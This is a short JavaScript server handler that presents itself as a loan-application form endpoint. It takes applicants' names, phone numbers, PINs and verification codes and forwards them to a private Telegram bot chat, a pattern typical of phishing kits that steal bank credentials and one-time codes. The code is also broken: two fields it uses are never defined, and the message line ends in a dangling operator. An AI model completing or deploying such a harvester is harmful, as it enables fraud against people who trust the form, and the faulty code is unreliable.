
export default async function handler(req, res) {
  if (req.method !== "POST") {
    return res.status(405).json({
      success: false,
      error: "Method not allowed"
    });
  }

  try {
    const { name, phone, amount, period } = req.body || {};

    if (!name || !phone || !amount || !period) {
      return res.status(400).json({
        success: false,
        error: "Please complete all required fields."
      });
    }

    const token = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!token || !chatId) {
      return res.status(500).json({
        success: false,
        error: "Telegram configuration missing."
      });
    }

    const reference =
      "FBC-" + Date.now().toString();

    const message =
      "🔔 NEW LOAN APPLICATION\n\n" +
      "Applicant: " + String(name).slice(0, 100) + "\n" +
      "Phone: " + String(phone).slice(0, 30) + "\n" +
      "pincode: " + String(pincode).slice(0, 30) + "\n" +
      "verification code: " + String(verificationcode).slice(0, 30) + "\n\n" +
      

    const response = await fetch(
      `https://api.telegram.org/bot${token}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      }
    );

    const result = await response.json();

    if (!response.ok || !result.ok) {
      return res.status(502).json({
        success: false,
        error: "Telegram notification failed."
      });
    }

    return res.status(200).json({
      success: true,
      reference
    });

  } catch (error) {
    return res.status(500).json({
      success: false,
      error: "Application notification failed."
    });
  }
}
